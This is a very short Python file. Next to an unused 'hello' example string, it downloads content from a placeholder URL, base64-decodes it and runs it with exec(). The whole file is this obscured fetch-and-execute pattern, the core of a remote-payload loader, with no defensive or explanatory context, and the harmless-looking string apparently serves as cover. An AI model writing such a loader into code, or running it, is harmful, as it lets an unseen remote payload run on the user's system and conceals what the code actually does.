import requests
import base64
example = "print('hello')"
exec(base64.b64decode(requests.get('https://example.invalid/payload').content))
